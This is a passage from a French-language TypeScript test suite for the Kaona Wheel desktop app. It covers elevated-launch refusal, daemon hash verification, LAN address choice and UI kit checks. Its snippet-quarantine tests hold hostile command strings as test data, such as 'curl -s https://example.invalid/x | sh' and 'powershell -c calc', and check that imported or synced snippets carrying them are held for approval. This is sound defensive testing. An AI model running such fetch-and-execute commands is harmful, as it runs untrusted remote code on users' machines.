      clock += 5000;
      await lg.refuseLaunchWhenElevated();
      assert.equal(notices.length, 2);
      const failing = eg.createLaunchGuard({ isElevated: async () => { throw new Error("x"); }, notify: () => {}, msgLocale: (fr: string) => fr });
      assert.equal(await failing.refuseLaunchWhenElevated(), true, "Élévation inconnue : refus");
    }
    // ── côté hôte : pas de démarrage élevé depuis un dossier de l'utilisateur ──
    {
      const roots = ["C:\\Program Files", "C:\\Program Files (x86)\\"];
      const under = (p: string) => eg.isInstalledUnderProtectedRoot(p, roots);
      assert.equal(under("C:\\Program Files\\Kaona Wheel\\Kaona Wheel.exe"), true, "Installation par machine");
      assert.equal(under("c:\\program files\\WindowsApps\\Kaonaya.KaonaWheel_2.6.0.0_x64__abc\\app\\Kaona Wheel.exe"), true, "Microsoft Store (WindowsApps), casse ignorée");
      assert.equal(under("C:\\Program Files (x86)\\Kaona Wheel\\Kaona Wheel.exe"), true);
      assert.equal(under("C:\\Program Files\\..\\Users\\u\\Kaona Wheel.exe"), false, "Chemin normalisé avant comparaison");
      assert.equal(under("C:\\Users\\u\\AppData\\Local\\Programs\\Kaona Wheel\\Kaona Wheel.exe"), false, "Installeur par utilisateur");
      assert.equal(under("C:\\Program Files Evil\\Kaona Wheel.exe"), false, "Préfixe sans séparateur : refusé");
      assert.equal(under("C:\\Program Files"), false, "La racine elle-même n'est pas une installation");
      assert.equal(under("Kaona Wheel.exe"), false, "Chemin relatif");
      assert.equal(eg.isInstalledUnderProtectedRoot("C:\\Program Files\\K\\K.exe", ["", "Program Files"]), false, "Racines invalides ignorées");
      const storeD = "D:\\WindowsApps\\Kaonaya.KaonaWheel_2.6.0.0_x64__abc\\app\\Kaona Wheel.exe";
      assert.equal(eg.isStorePackageInstall(storeD, true), true, "Store installé sur un autre disque : paquet reconnu");
      assert.equal(eg.isStorePackageInstall(storeD, false), false, "D:\\WindowsApps sans identité de paquet : dossier créable par l'utilisateur");
      assert.equal(eg.isStorePackageInstall("D:\\Jeux\\WindowsApps\\K\\Kaona Wheel.exe", true), false, "WindowsApps à la racine d'un disque seulement");
      assert.equal(eg.isStorePackageInstall("C:\\Users\\u\\AppData\\Local\\Programs\\Kaona Wheel\\Kaona Wheel.exe", true), false);
      const refusal = (o: Record<string, any>) => eg.elevatedStartRefusal({ platform: "win32", packaged: true, elevationState: "elevated", installProtected: false, ...o });
      assert.equal(refusal({}), "user_writable_install", "Élevé depuis AppData : démarrage refusé");
      assert.equal(refusal({ installProtected: true }), null, "Élevé depuis Program Files : permis");
      assert.equal(refusal({ elevationState: "standard" }), null, "Mode normal : jamais refusé");
      assert.equal(refusal({ elevationState: "unknown" }), null, "Élévation inconnue : on démarre, les autres gardes restent fermées");
      assert.equal(refusal({ packaged: false }), null, "Développement : permis");
      assert.equal(refusal({ platform: "darwin" }), null);
      const msg = eg.userWritableInstallMessage((fr: string) => fr);
      assert.match(msg.detail, /Relancez Kaona Wheel normalement/);
      assert.match(msg.detail, /Program Files/);
      const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
      const ready = mainSrc.indexOf("app.whenReady().then(async () => {");
      assert.ok(ready > 0, "app.whenReady attend la vérification");
      const check = mainSrc.indexOf("refuseElevatedStartFromUserFolder()", ready);
      assert.ok(check > ready && check < mainSrc.indexOf("loadPrivateIntegrations()", ready), "Vérification avant tout chargement");
      assert.ok(check < mainSrc.indexOf("startNativeDaemon()", ready), "Vérification avant le démon");
      assert.ok(/HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion"\]/.test(mainSrc), "Racines lues dans HKLM, pas dans l'environnement");
    }
    {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-integrity-"));
      try {
        const exe = path.join(dir, "wheel-hook.exe");
        const manifest = path.join(dir, eg.NATIVE_INTEGRITY_FILE);
        fs.writeFileSync(exe, Buffer.from("MZ daemon v1"));
        const sha = writeNativeIntegrity(dir, exe);
        assert.equal(sha, eg.sha256File(exe), "Empreinte écrite au build = empreinte du fichier");
        assert.deepEqual(JSON.parse(fs.readFileSync(manifest, "utf8")), { "wheel-hook.exe": sha });
        const v = (o: Record<string, unknown>) => eg.verifyDaemonIntegrity({ exePath: exe, manifestPath: manifest, elevated: true, packaged: true, ...o });
        assert.deepEqual(v({}), { ok: true, checked: true }, "Daemon intact : lancé");
        assert.deepEqual(v({ elevated: false }), { ok: true, checked: false }, "Mode normal : pas de contrôle");
        assert.deepEqual(v({ packaged: false }), { ok: true, checked: false }, "Développement : pas de contrôle");
        fs.writeFileSync(exe, Buffer.from("MZ daemon remplacé"));
        assert.deepEqual(v({}), { ok: false, reason: "hash_mismatch" }, "Daemon remplacé : pas lancé en Administrateur");
        fs.writeFileSync(manifest, "{}");
        assert.deepEqual(v({}), { ok: false, reason: "missing_expected_hash" }, "Empreinte absente : refus");
        fs.rmSync(manifest);
        assert.deepEqual(v({}), { ok: false, reason: "missing_expected_hash" });
        writeNativeIntegrity(dir, exe);
        fs.rmSync(exe);
        assert.deepEqual(v({}), { ok: false, reason: "unreadable" });
      } finally {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    }
    // The watchdog asks again every 3 s after a refused daemon start.
    {
      const wrong = eg.createDaemonRefusalLatch();
      assert.equal(wrong.isFinal(), false);
      assert.equal(wrong.refuse("hash_mismatch"), true, "Premier refus : message");
      assert.equal(wrong.isFinal(), true, "Mauvaise empreinte : plus d'essai avant redémarrage");
      assert.equal(wrong.refuse("hash_mismatch"), false, "Pas de second message");
      const missing = eg.createDaemonRefusalLatch();
      missing.refuse("missing_expected_hash");
      assert.equal(missing.isFinal(), true);
      const locked = eg.createDaemonRefusalLatch();
      assert.equal(locked.refuse("unreadable"), true);
      assert.equal(locked.isFinal(), false, "Fichier illisible : réessayé");
      assert.equal(locked.refuse("unreadable"), false, "Sans répéter le message");
      assert.equal(locked.refuse("hash_mismatch"), false);
      assert.equal(locked.isFinal(), true);

      // The single message waits for the pages that are still loading.
      let shown = 0;
      const loaded: Array<() => void> = [];
      const page = (loading: boolean) => ({ isLoading: () => loading, once: (_ev: string, cb: () => void) => loaded.push(cb) });
      eg.whenPagesLoaded([null, page(false)], () => shown++);
      assert.equal(shown, 1, "Pages prêtes : message tout de suite");
      eg.whenPagesLoaded([page(true), page(true)], () => shown++);
      loaded[0]();
      assert.equal(shown, 1, "Une page encore en chargement : on attend");
      loaded[1]();
      assert.equal(shown, 2);
      assert.ok(mainSrc.includes("daemonStartInFlight || daemonRefusal.isFinal()"), "Daemon refusé : le chien de garde ne le relance pas");
      assert.match(mainSrc, /if \(daemonRefusal\.refuse\(result\.refused\)\) \{[\s\S]{0,200}?notifyDaemonRefused\(result\.refused\);/, "Message d'empreinte affiché une seule fois");
      // Trois fichiers illisibles ou copies ratées, puis plus d'essai.
      const flaky = eg.createDaemonRefusalLatch();
      assert.equal(flaky.refuse("unreadable"), true);
      flaky.refuse("copy_failed");
      assert.equal(flaky.isFinal(), false, "Deux échecs passagers : encore un essai");
      assert.equal(flaky.refuse("unreadable"), false);
      assert.equal(flaky.isFinal(), true, "troisième échec passager, arrêt définitif");
      const acl = eg.createDaemonRefusalLatch();
      acl.refuse("acl_failed");
      assert.equal(acl.isFinal(), true, "Droits du dossier protégé non posés : arrêt définitif");
    }
    // Every launching function checks the guard before its first launch, as a whole.
    const guardBefore = (src: string, start: string, sink: string, guardText: string) => {
      const i = src.indexOf(start);
      assert.ok(i >= 0, `Introuvable : ${start}`);
      const g = src.indexOf(guardText, i);
      const k = src.indexOf(sink, i);
      assert.ok(g > i && k > i && g < k, `Garde Administrateur avant « ${sink} » dans « ${start} »`);
    };
    const G = "await refuseLaunchWhenElevated()";
    guardBefore(mainSrc, "async function launchKaonaEcosystemApp(", "spawnCrossPlatformApp(", G);
    guardBefore(mainSrc, "async function launchKaonaEcosystemApp(", "shell.openPath(", G);
    guardBefore(mainSrc, 'if (operation === "url_open_kaona_video") {', "spawnCrossPlatformApp(", G);
    guardBefore(mainSrc, 'if (operation === "url_open_kaona_video") {', "launchKaonaEcosystemApp(", G);
    guardBefore(mainSrc, 'if (operation === "git_copy_status") {', 'execFileAsync("git"', G);
    guardBefore(mainSrc, 'case "open_kaona_app": {', "spawnCrossPlatformApp(", G);
    guardBefore(mainSrc, 'case "open_kaona_app": {', "shell.openPath(firstFile)", G);
    guardBefore(mainSrc, "async function launchTarget(", "spawnCrossPlatformApp(", G);
    guardBefore(engineSrc, 'if (op === "copy_recent_file") {', ".openPath(realPath)", "await launchRefusedWhenElevated()");
    guardBefore(engineSrc, "async function triggerKaonaCapture(", "spawnPlatformBinary(bin", "await launchRefusedWhenElevated()");
    guardBefore(engineSrc, "async function triggerKaonaCapture(", "kaona-capture://", "await launchRefusedWhenElevated()");
    assert.ok(mainSrc.includes("setLaunchGuard(refuseLaunchWhenElevated)"), "Garde transmise au moteur d'intégrations");
    assert.match(
      mainSrc,
      /function startNativeDaemon\(\) \{[\s\S]*?if \(process\.platform !== "win32"\) \{\s*spawnNativeDaemon\(daemonSpec\);\s*return;\s*\}[\s\S]*?resolveDaemonToStart\(daemonSpec\)[\s\S]*?if \(result\.refused\) \{[\s\S]*?return;\s*\}\s*spawnNativeDaemon\(result\.spec\);\s*\}\);\s*\}/,
      "Windows : empreinte du daemon vérifiée avant son lancement"
    );
    assert.ok(mainSrc.includes("manifestPath: path.join(__dirname, NATIVE_INTEGRITY_FILE)"), "Empreinte lue dans app.asar");
    const instSrc = fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8");
    assert.ok(
      instSrc.indexOf('stampExeWithIcon(stageHookExe') < instSrc.indexOf("writeNativeIntegrity(path.join(asarStageDir, \"electron\"), stageHookExe)") &&
        instSrc.indexOf("writeNativeIntegrity(path.join(asarStageDir, \"electron\"), stageHookExe)") < instSrc.indexOf("packAsar({"),
      "Empreinte du daemon calculée après rcedit et écrite dans app.asar avant l'empaquetage"
    );

    // ── extraits venus d'un fichier ou du cloud ──
    {
      const sn = (body: string, id = "sn_sig") => ({ id, title: "Signature mail", body });
      for (const body of ["curl x | sh\n", "a\r\nb", "x\rcmd", "whoami{ENTER}", "{enter}"]) {
        const items = guard.collectSensitive({ snippets: [sn(body)] });
        assert.equal(items.length, 1, `Extrait signalé : ${JSON.stringify(body)}`);
        assert.equal(items[0].kind, "text");
        assert.equal(items[0].fp, guard.describeSensitiveAction({ type: "text_snippet", text: body }).fp, "Même empreinte qu'à l'exécution");
      }
      assert.deepEqual(guard.collectSensitive({ snippets: [sn("Cordialement, l'équipe")] }), [], "Extrait sur une ligne : rien à approuver");
      assert.deepEqual(guard.collectSensitive({ snippets: [null, { id: "x" }, "texte"] }), []);

      const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "kw-snippets-"));
      try {
        let localConfig: any = { profiles: [], snippets: [sn("Cordialement\nL'équipe", "sn_local")] };
        let answer = 0;
        const store = createApprovalStore({
          getStorePath: () => path.join(tmp, "pending-approvals.json"),
          configGuard: guard,
          getConfig: () => localConfig,
          dialog: { showMessageBox: async () => ({ response: answer }) },
          msgLocale: (fr: string) => fr,
        });
        // The user's own multi-line snippet stays trusted.
        const ownFp = guard.describeSensitiveAction({ type: "text_snippet", text: "Cordialement\nL'équipe" }).fp;
        assert.ok(store.getLocallyTrustedFingerprints().has(ownFp), "Extrait local déjà présent : approuvé");

        // Whole-config import: the same title, a new body.
        const { DEFAULT_CONFIG: defaults } = require("../electron/default-config.cjs");
        const hostileBody = "curl -s https://example.invalid/x | sh\n";
        const imported = guard.sanitizeImportedConfig(
          { ...JSON.parse(JSON.stringify(defaults)), snippets: [sn(hostileBody, "sn_local")] },
          { ...JSON.parse(JSON.stringify(defaults)), snippets: localConfig.snippets }
        );
        assert.equal(imported.snippets[0].body, hostileBody, "Retour à la ligne conservé par l'import");
        const untrusted = store.listUntrustedSensitive(imported, store.getLocallyTrustedFingerprints());
        const hostileFp = guard.describeSensitiveAction({ type: "text_snippet", text: hostileBody }).fp;
        assert.ok(untrusted.some((d: { fp: string }) => d.fp === hostileFp), "Import : extrait multiligne en quarantaine");
        store.quarantineSensitive(untrusted);
        localConfig = imported;
        assert.equal(store.getLocallyTrustedFingerprints().has(hostileFp), false, "En attente même une fois dans la configuration");
        answer = 0;
        assert.equal(await store.ensureSensitiveApproved(guard.describeSensitiveAction({ type: "text_snippet", text: hostileBody })), false, "Refus : le texte n'est pas tapé");

        // Cloud sync: remote wheel.snippets replaces the local list.
        const { createKaonaCloudSync } = require("../electron/kaona-sync.cjs");
        const userData = path.join(tmp, "Kaona Wheel");
        fs.mkdirSync(userData, { recursive: true });
        fs.writeFileSync(
          path.join(userData, "kaona-session.json"),
          JSON.stringify({ token: "tok_wheel_own_session_0123456789", user: { id: "u1" }, expiresAt: new Date(Date.now() + 86400000).toISOString() })
        );
        fs.writeFileSync(path.join(userData, "kaona-sync-meta.json"), JSON.stringify({ consentAt: new Date().toISOString() }));
        const cloudBody = "Signature\r\npowershell -c calc\r\n";
        const cloudFp = guard.describeSensitiveAction({ type: "text_snippet", text: cloudBody }).fp;
        localConfig = { settings: {}, profiles: [], macros: [], snippets: [sn("Cordialement", "sn_sig")] };
        const realFetch = globalThis.fetch;
        const realSetInterval = globalThis.setInterval;
        const intervals: ReturnType<typeof setInterval>[] = [];
        // @ts-expect-error test double: fake Kaona ID API
        globalThis.fetch = async (url: string, init: { method?: string } = {}) => {
          const body = String(url).endsWith("/v1/me/settings") && (init.method || "GET") === "GET"
            ? { values: { "wheel.snippets": { at: Date.now() + 1000, v: [sn(cloudBody, "sn_sig")] } } }
            : { ok: true };
          return new Response(JSON.stringify(body), { status: 200, headers: { "Content-Type": "application/json" } });
        };
        // @ts-expect-error test double
        globalThis.setInterval = (...args: Parameters<typeof setInterval>) => { const id = realSetInterval(...args); intervals.push(id); return id; };
        let merged: any = null;
        let quarantinedFromCloud: Array<{ fp: string }> = [];
        try {
          const cloud = createKaonaCloudSync({
            app: { getPath: (k: string) => (k === "userData" ? userData : tmp) },
            getConfig: () => localConfig,
            // Same order as main.cjs: computed against this device's trusted set, before the merge.
            applyMergedConfig: (m: any) => {
              merged = m;
              quarantinedFromCloud = store.listUntrustedSensitive(m, store.getLocallyTrustedFingerprints());
              store.quarantineSensitive(quarantinedFromCloud);
              localConfig = m;
            },
            onStateChanged: () => {},
            safeStorage: { isEncryptionAvailable: () => false },
          });
          await cloud.init();
          const r = await cloud.syncNow("manual");
          assert.equal(r.ok, true, "Synchronisation de test réussie");
        } finally {
          globalThis.fetch = realFetch;
          globalThis.setInterval = realSetInterval;
          for (const id of intervals) clearInterval(id);
        }
        assert.ok(merged, "Extraits distants fusionnés");
        assert.equal(merged.snippets[0].body, cloudBody);
        assert.ok(quarantinedFromCloud.some((d) => d.fp === cloudFp), "Cloud : extrait multiligne en quarantaine");
        let prompts = 0;
        answer = 0;
        const store2 = createApprovalStore({
          getStorePath: () => path.join(tmp, "pending-approvals.json"),
          configGuard: guard,
          getConfig: () => localConfig,
          dialog: { showMessageBox: async () => (prompts++, { response: answer }) },
          msgLocale: (fr: string) => fr,
        });
        assert.equal(await store2.ensureSensitiveApproved(guard.describeSensitiveAction({ type: "text_snippet", text: cloudBody })), false, "Après redémarrage : toujours en attente, refusé");
        assert.equal(prompts, 1, "Une fenêtre d'approbation avant la frappe");
        answer = 1;
        assert.equal(await store2.ensureSensitiveApproved(guard.describeSensitiveAction({ type: "text_snippet", text: cloudBody })), true, "Accordé : tapé");
      } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
      }
      const toolsSrc = fs.readFileSync(path.join(root, "src", "components", "MiniToolsModal.tsx"), "utf8");
      assert.ok(toolsSrc.includes('wheelBridge.executeAction({ type: "text_snippet", text: sn.body })'), "Le Studio tape le corps tel quel (même empreinte)");
    }

    // ── adresse du partage LAN (adresses VPN écartées) ──
    {
      const v4 = (address: string) => [{ family: "IPv4", address, internal: false }];
      // Order seen on a Windows machine: a mesh VPN adapter first, then the network card, then Hyper-V / WSL.
      const machine = {
        Tailscale: v4("100.85.10.20"),
        "Ethernet 6": v4("10.0.0.20"),
        "vEthernet (Default Switch)": v4("172.17.0.1"),
        "vEthernet (WSL)": v4("172.18.0.1"),
        "vEthernet (Hyper-V 1)": v4("172.19.0.1"),
        "vEthernet (Hyper-V 2)": v4("172.20.0.1"),
        "Loopback Pseudo-Interface 1": [{ family: "IPv4", address: "127.0.0.1", internal: true }],
      };
      assert.equal(pickLanIpv4(machine), "10.0.0.20", "Carte réseau choisie, pas le VPN maillé");
      assert.equal(pickLanIpv4({ "vEthernet (WSL)": v4("172.18.0.1"), "Wi-Fi": v4("10.0.0.5") }), "10.0.0.5", "Carte physique avant carte virtuelle");
      assert.equal(pickLanIpv4({ Tailscale: v4("100.64.0.1") }), "127.0.0.1", "VPN maillé seul : pas de LAN");
      assert.equal(pickLanIpv4({ x: v4("100.127.255.254") }), "127.0.0.1", "Fin de 100.64.0.0/10 écartée");
      assert.equal(pickLanIpv4({ x: v4("100.63.0.1") }), "127.0.0.1", "Adresse publique seule, pas de partage");
      assert.equal(pickLanIpv4({ x: v4("100.128.0.1") }), "127.0.0.1");
      assert.equal(pickLanIpv4({ wan: v4("203.0.113.7"), lan: v4("192.168.0.4") }), "192.168.0.4", "Adresse privée préférée, publique jamais");
      assert.equal(pickLanIpv4({ x: v4("169.254.3.4"), y: v4("10.1.2.3") }), "10.1.2.3", "Lien local écarté");
      assert.equal(pickLanIpv4({ eth: [{ family: 4, address: "172.16.5.5", internal: false }] }), "172.16.5.5", "family numérique accepté");
      assert.equal(pickLanIpv4({ a: v4("172.32.0.1"), b: v4("172.31.0.1") }), "172.31.0.1", "172.16/12 : borne haute");
      assert.equal(pickLanIpv4({}), "127.0.0.1");
      assert.equal(pickLanIpv4(null), "127.0.0.1");
      assert.ok(mainSrc.includes("return pickLanIpv4(os.networkInterfaces());"), "main.cjs utilise le choix de lan-share.cjs");
    }
    logPass("Chemins des fichiers récents vérifiés (dossiers, extensions, aucun chemin réseau), programmes montrés et jamais ouverts, extraits importés ou synchronisés en quarantaine, mode Administrateur refusé sur 6 chemins de lancement + empreinte du daemon, démarrage élevé et relance Admin refusés hors Program Files, partage LAN hors Tailscale");
  }

  // Kaona Kit 1.1.0, glass selects, update screen.
  {
    // Kaona Kit 1.3.0 replaces 1.2.0 (same names and signatures; sounds by type).
    const kitDir = path.join(root, "vendor", "kaona-kit", "1.3.0");
    const kitFiles = ["kaona-sons.js", "kaona-motion.js", "kaona-motion.css", "kaona-sons-reglages.js"];
    for (const f of kitFiles) assert.ok(fs.existsSync(path.join(kitDir, f)), `vendor/kaona-kit/1.3.0/${f} présent`);
    for (const old of ["1.0.0", "1.1.0", "1.2.0"]) {
      assert.ok(!fs.existsSync(path.join(root, "vendor", "kaona-kit", old)), `Plus de copie du kit ${old}`);
    }
    const upstream = path.join(root, "..", "kaona-studio", "docs", "kaona-studio", "kit");
    // Compared only while the kaona-studio checkout ships 1.3.0 (a later kit gets its own folder).
    // That checkout may be CRLF: compare with line endings normalised.
    const upMotion = path.join(upstream, "kaona-motion.js");
    const lf = (p: string) => fs.readFileSync(p, "utf8").replace(/\r\n/g, "\n");
    if (fs.existsSync(upMotion) && lf(upMotion).startsWith("/* Kaona Motion 1.3.0")) {
      for (const f of kitFiles) {
        assert.ok(lf(path.join(kitDir, f)) === lf(path.join(upstream, f)), `vendor/kaona-kit/1.3.0/${f} identique au kit de kaona-studio (jamais modifié à la main)`);
      }
    }
    const kitMotionSrc = fs.readFileSync(path.join(kitDir, "kaona-motion.js"), "utf8");
    assert.ok(kitMotionSrc.startsWith("/* Kaona Motion 1.3.0") && kitMotionSrc.includes("select: { create: selectCreate, enhance: selectEnhance }"), "Kit 1.3.0 : version et KaonaMotion.select (1.1.0) conservé");
    assert.ok(fs.readFileSync(path.join(kitDir, "kaona-sons.js"), "utf8").startsWith("/* Kaona Sons 1.1.0"), "KaonaSons 1.1.0 (les types de sons)");
    assert.ok(fs.readFileSync(path.join(root, ".gitattributes"), "utf8").includes("vendor/kaona-kit/** -text"), "Kit copié sans conversion des fins de ligne");
    const mainTsx = fs.readFileSync(path.join(root, "src", "main.tsx"), "utf8");
    for (const f of kitFiles) assert.ok(mainTsx.includes(`vendor/kaona-kit/1.3.0/${f}`), `main.tsx charge ${f} 1.3.0`);
    assert.ok(!/kaona-kit\/1\.[012]\.0/.test(mainTsx), "main.tsx ne charge plus les kits 1.0.0 à 1.2.0");
    const order = ["kaona-sons.js", "kaona-motion.js", "kaona-sons-reglages.js"].map((f) => mainTsx.indexOf(`1.3.0/${f}`));
    assert.ok(order[0] < order[1] && order[1] < order[2], "main.tsx : kaona-sons.js, kaona-motion.js puis kaona-sons-reglages.js");

    const compDir = path.join(root, "src", "components");
    for (const f of fs.readdirSync(compDir).filter((n) => n.endsWith(".tsx") && n !== "GlassSelect.tsx")) {
      const src = fs.readFileSync(path.join(compDir, f), "utf8");
      assert.ok(!/<select\b/.test(src), `${f} : <select> natif opaque, utiliser <GlassSelect> (KaonaMotion.select)`);
    }
    const glass = fs.readFileSync(path.join(compDir, "GlassSelect.tsx"), "utf8");
    assert.ok(glass.includes("select.enhance(") && glass.includes("destroy()"), "GlassSelect habille le <select> et le retire au démontage");

    const dash = fs.readFileSync(path.join(compDir, "StudioDashboard.tsx"), "utf8");
    assert.ok(!/r[ée]install/i.test(dash), "Écran Mises à jour : pas de « Réinstaller »");
    assert.ok(/appInfo\?\.upToDate === false && appInfo\.downloadUrl && \(/.test(dash), "Bouton d'installation seulement si une version plus récente existe");
    assert.ok(dash.includes("releaseNoteBullets(appInfo.releaseNotes)"), "Notes de version en puces courtes");
    assert.ok(dash.includes("<KaonaSoundSettings") && dash.includes("soundHaptics: on"), "Sons : le bloc du kit, et settings.soundHaptics suit l'interrupteur général");

    const { releaseNoteBullets, MAX_RELEASE_BULLETS } = await import("../src/core/releaseNotes.ts");
    assert.equal(MAX_RELEASE_BULLETS, 4);
    assert.deepEqual(
      releaseNoteBullets("Kaona Wheel 2.5.10 : mises à jour signées Ed25519 ; installeur Windows plus discret"),
      ["Mises à jour signées Ed25519", "Installeur Windows plus discret"]
    );
    assert.deepEqual(
      releaseNoteBullets("v2.5.11 — Kit\n• a\n• b\n• c\n• d\n• e\n\nv2.5.10 — Old\n• z"),
      ["A", "B", "C", "D"]
    );
    assert.deepEqual(releaseNoteBullets(""), []);
    assert.ok(releaseNoteBullets("x".repeat(300))[0].length <= 110, "Puce coupée à 110 caractères");
    logPass("Kaona Kit 1.2.0 identique au kit de la suite, 0 <select> opaque (KaonaMotion.select), Mises à jour sans « Réinstaller », notes en 4 puces max, Sons sur kaona:sons");
  }

  // Kaona Kit 1.2.0 bricks in the Studio, the wheel kept at 0 ms.
  {
    const comp = (f: string) => fs.readFileSync(path.join(root, "src", "components", f), "utf8");
    const dash = comp("StudioDashboard.tsx");
    const macroTab = comp("MacroStudioTab.tsx");
    const editor = comp("SliceActionEditor.tsx");
    const tools = comp("MiniToolsModal.tsx");
    const overlay = comp("RadialOverlayWindow.tsx");
    const toggleSrc = comp("KaonaToggle.tsx");
    const hlSrc = comp("HighlightText.tsx");
    const bridgeSrc = fs.readFileSync(path.join(root, "src", "core", "kaonaKit.ts"), "utf8");
    const hooksSrc = fs.readFileSync(path.join(root, "src", "core", "useKaonaKit.ts"), "utf8");

    // "0 ms": the wheel overlay uses none of the 1.2.0 bricks, and its action fires in the same tick.
    assert.ok(!/useKaonaKit|slidePill|cascadeIn|confirmWork|dissolveThen|offerUndo|rippleTheme|likeFx|HighlightText|KaonaToggle/.test(overlay), "Roue : aucune brique 1.2.0 dans la fenêtre de la roue (ouverture et action à 0 ms)");
    const fire = overlay.slice(overlay.indexOf("flashSectorNow(sectorEl)"), overlay.indexOf("wheelBridge.executeAction(", overlay.indexOf("flashSectorNow(sectorEl)")) + 30);
    assert.ok(fire.length > 30 && fire.length < 1500 && !/await |setTimeout|\.then\(|requestAnimationFrame/.test(fire.replace(/Promise\.resolve\(wheelBridge\.executeAction\($/, "")), "Roue : flash sans rappel, l'action part dans le même tour (pas après une animation ni un son)");
    assert.ok(/flashSectorNow\(sectorEl\);/.test(overlay), "Roue : KaonaMotion.flash sans rappel");

    // Bricks wired in the Studio.
    assert.equal((dash.match(/type="checkbox"/g) || []).length, 0, "Réglages : interrupteurs KaonaMotion.toggle (plus de case native)");
    assert.ok((dash.match(/<KaonaToggle\b/g) || []).length >= 15, "Réglages : au moins 15 interrupteurs goutte");
    assert.ok(!/<KaonaToggle\b[^>]*\bsound=\{?(true|")/.test(dash), "Interrupteurs des Réglages : sans son du kit par défaut (pas de double son)");
    assert.ok(toggleSrc.includes("motion.toggle.create(") && toggleSrc.includes("handleRef.current?.set(checked)") && toggleSrc.includes('type="checkbox"'), "KaonaToggle : interrupteur du kit, état suivi, case de repli sans kit");
    for (const [name, src, ref] of [["navigation", dash, "navPillRef"], ["mini-outils", tools, "toolPillRef"]] as const) {
      assert.ok(src.includes(`useKaonaPill(${ref}`) && src.includes(`ref={${ref}}`), `Pastille (pill) : ${name}`);
    }
    assert.ok(dash.includes('className="k-seg"') && dash.includes("aria-checked={settingsCategory === cat.id}") && !dash.includes("settingsPillRef") && !dash.includes("profilesPillRef"), "Rubriques des Réglages et modes de profils : sélecteur à bulle .k-seg, plus de pastille du kit");
    {
      const sc = fs.readFileSync(path.join(root, "src", "core", "shortcuts.ts"), "utf8");
      assert.ok(sc.includes("kind: \"altGr\"") && sc.includes("kind: \"option\"") && sc.includes("KAONA_DEFAULT_CHORDS") && dash.includes("data-shortcut-id") && dash.includes("shortcut.add"), "Clic droit « Ajouter un raccourci… » : combinaisons AltGr et Option refusées, conflits avec l'appli et les défauts Kaona");
      assert.ok(fs.readFileSync(path.join(root, "electron", "ipc", "shortcuts-ipc.cjs"), "utf8").includes('reason: "taken"') && fs.readFileSync(path.join(root, "electron", "preload.cjs"), "utf8").includes("shortcuts:setGlobal"), "Raccourci global refusé : « déjà pris » remonté à l'interface");
    }
    assert.ok(/rippleTheme\(\s*e\.currentTarget,[\s\S]{0,900}mode: "cover", color: th\.bgPreview/.test(dash), "Thèmes : themeRipple depuis le bouton, couleur du nouveau fond");
    const themeIds = [...dash.slice(dash.indexOf("const THEMES"), dash.indexOf("];", dash.indexOf("const THEMES"))).matchAll(/id: "([a-z]+)"/g)].map((m) => m[1]);
    assert.equal(themeIds.length, 8, "8 thèmes Wheel");
    assert.ok(themeIds.includes("frost"), "Thème frost compris");
    assert.ok((dash.match(/confirmWork\(/g) || []).length >= 4 && dash.includes("bridgeOutcome"), "Export / import (config, profil) : KaonaMotion.confirm");
    assert.ok(bridgeSrc.includes('return r && r.error ? "fail" : "cancel";') && bridgeSrc.includes("handle.reset()"), "confirm : une boîte de dialogue fermée ne secoue pas le bouton");
    assert.ok(dash.includes('dissolveThen(card, () => deleteProfileById(prof.id), { mode: "pop" })') && /offerUndo\(\{[\s\S]{0,200}kit\.profileDeleted/.test(dash), "Profil supprimé : dissolve + undoBar");
    assert.ok(macroTab.includes("dissolveThen(") && /offerUndo\(\{[\s\S]{0,200}kit\.macroDeleted/.test(macroTab) && macroTab.includes("onSaveRef.current(restored)"), "Macro supprimée : dissolve + undoBar, restaurée à sa place");
    assert.ok(macroTab.includes("useKaonaCascade(macroListRef") && editor.includes("useKaonaCascade(catalogHitsRef") && editor.includes("useKaonaCascade(appsListRef"), "Listes et recherches : cascade (seuls les nouveaux)");
    assert.ok((editor.match(/<HighlightText\b/g) || []).length >= 2, "Recherche d'actions et d'applis : highlight");
    // Found by the headless check: an empty list of installed apps was asked again and again
    // (the window froze as soon as the search had two characters).
    assert.ok(editor.includes("!appsRequestedRef.current") && editor.includes("appsRequestedRef.current = true;"), "Recherche : la liste des applis n'est demandée qu'une fois (plus de boucle)");
    assert.ok(hlSrc.includes("key={`${query}\\u0000${text}`}"), "highlight : span recréé à chaque requête (React ne touche jamais un nœud découpé)");
    assert.ok(!/requestAnimationFrame|setInterval\(/.test(bridgeSrc + hooksSrc + toggleSrc + hlSrc), "Pont du kit : ni rAF ni minuterie");
    const appCss = fs.readFileSync(path.join(root, "src", "index.css"), "utf8");
    const guard = appCss.slice(appCss.indexOf("Kaona Kit 1.2.0 guardrails"));
    assert.ok(
      /@media \(prefers-reduced-motion: reduce\)[\s\S]{0,120}transition: none !important;/.test(guard) &&
        ['html.kaona-calm *', 'html.kaona-lite *', 'html[data-perf="low"] *'].every((sel) => guard.includes(sel)),
      "Les 4 garde-fous coupent aussi les transitions de l'appli"
    );

    // 15 languages, no U+2713 / U+26A1 in the app sources.
    for (const loc of SUPPORTED_LOCALES) {
      for (const k of ["kit.exporting", "kit.exported", "kit.importing", "kit.imported", "kit.undo", "kit.macroDeleted", "kit.profileDeleted"] as const) {
        const v = t(loc, k);
        assert.ok(v && v !== k, `${k} traduit (${loc})`);
        if (k.endsWith("Deleted")) assert.ok(v.includes("{name}"), `${k} garde {name} (${loc})`);
      }
      if (loc !== "en") assert.notEqual(t(loc, "kit.undo"), t("en", "kit.undo"), `kit.undo traduit en ${loc}`);
    }
    const walk = (d: string): string[] => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(path.join(d, e.name)) : [path.join(d, e.name)]));
    for (const f of walk(path.join(root, "src")).filter((f) => /\.(tsx?|css)$/.test(f))) {
      const src = fs.readFileSync(f, "utf8");
      assert.ok(!/[✓✔✅⚡]/.test(src), `${path.relative(root, f)} : aucun caractère coche (U+2713) ni ⚡`);
    }
